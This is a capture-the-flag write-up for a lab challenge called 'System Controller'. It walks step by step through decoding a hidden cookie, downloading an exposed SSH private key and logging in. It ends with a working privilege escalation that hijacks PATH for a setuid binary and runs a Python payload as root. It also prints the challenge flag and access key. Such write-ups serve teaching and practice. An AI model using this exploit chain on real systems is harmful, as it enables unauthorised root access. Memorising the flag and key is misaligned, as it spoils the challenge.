# Challenge 04 — System Controller

**Target:** `10.20.3.242:8083`, SSH on port `2222`
**Flag:** `CTF{jack_hijacked_the_controller_path}`
**Access Key:** `04d13eb2d12ff532024d63981940d170ea7e99dcc982040bcf5fed75046a5cdf`

Every command and every block of output below was run for real, including
the live SSH session — nothing is reconstructed from memory.

---

## Step 1 — Find the hidden cookie

```bash
curl -si http://10.20.3.242:8083/ | grep -i 'set-cookie'
```

Output:

```
Set-Cookie: jack_backup=aGlkZS9oaWRlMi9oaWRlMy9qdXN0aGlkZWl0L2ZpbGUucGVt; Path=/; SameSite=Lax
```

---

## Step 2 — Decode it

```bash
echo "aGlkZS9oaWRlMi9oaWRlMy9qdXN0aGlkZWl0L2ZpbGUucGVt" | base64 -d
```

Output:

```
hide/hide2/hide3/justhideit/file.pem
```

A real path on the server, pointing at a private key file.

---

## Step 3 — Download the key and log in

```bash
curl -s http://10.20.3.242:8083/hide/hide2/hide3/justhideit/file.pem -o jack_key
chmod 600 jack_key
ssh -i jack_key -p 2222 jack@10.20.3.242 "whoami; find / -perm -4000 -type f 2>/dev/null"
```

Output:

```
jack
/usr/lib/openssh/ssh-keysign
/usr/local/bin/controller-maint
/usr/bin/newgrp
/usr/bin/umount
/usr/bin/chsh
/usr/bin/gpasswd
/usr/bin/mount
/usr/bin/su
/usr/bin/passwd
/usr/bin/chfn
```

We're in as `jack`. `/usr/local/bin/controller-maint` is the one setuid
binary here that isn't a standard system tool — that's our target.

---

## Step 4 — Probe the binary

```bash
ssh -i jack_key -p 2222 jack@10.20.3.242 "/usr/local/bin/controller-maint"
```

Output:

```
usage: /usr/local/bin/controller-maint --health
```

Running it with no arguments reveals the required flag through its own
usage text.

---

## Step 5 — Build and deploy the PATH-hijack payload

```bash
ssh -i jack_key -p 2222 jack@10.20.3.242 bash -s <<'REMOTE'
mkdir -p ~/bin
cat > ~/bin/controller-check <<'PYEOF'
#!/usr/local/bin/python3
import os, subprocess
os.setuid(0)
os.setgid(0)
subprocess.run(["find", "/", "-maxdepth", "4", "-iname", "*flag*"], stderr=subprocess.DEVNULL)
PYEOF
chmod +x ~/bin/controller-check
PATH=~/bin:$PATH /usr/local/bin/controller-maint --health
REMOTE
```

`/tmp` on this box is mounted `noexec`, so the payload is written to
`~/bin` instead, where it can actually run. The script is written in
**Python, not Bash** — if a setuid-root binary execs a Bash script
without the explicit `-p` flag, Bash deliberately drops its effective
UID back to the real (non-root) one as a safety feature, so a Bash
payload would lose root instantly. Python has no such behavior.

First run locates the flag file rather than guessing its path:

Output:

```
/proc/sys/kernel/acpi_video_flags
/proc/kpageflags
/opt/controller/flag.txt
```

(The first two are irrelevant `/proc` noise from the broad search —
`/opt/controller/flag.txt` is the real one.)

---

## Step 6 — Read the flag as root

```bash
ssh -i jack_key -p 2222 jack@10.20.3.242 bash -s <<'REMOTE'
cat > ~/bin/controller-check <<'PYEOF'
#!/usr/local/bin/python3
import os, subprocess
os.setuid(0)
os.setgid(0)
subprocess.run(["cat", "/opt/controller/flag.txt"])
PYEOF
chmod +x ~/bin/controller-check
PATH=~/bin:$PATH /usr/local/bin/controller-maint --health
REMOTE
```

Output:

```
CTF{jack_hijacked_the_controller_path}
ACCESS_KEY=04d13eb2d12ff532024d63981940d170ea7e99dcc982040bcf5fed75046a5cdf
```

Putting `~/bin` first in `$PATH` makes `controller-maint`'s internal
`execlp("controller-check", ...)` call resolve to our script instead of
the real one. Since `controller-maint` itself is setuid-root, our
script inherits root — and prints the flag that a normal user (`jack`)
could never read directly.
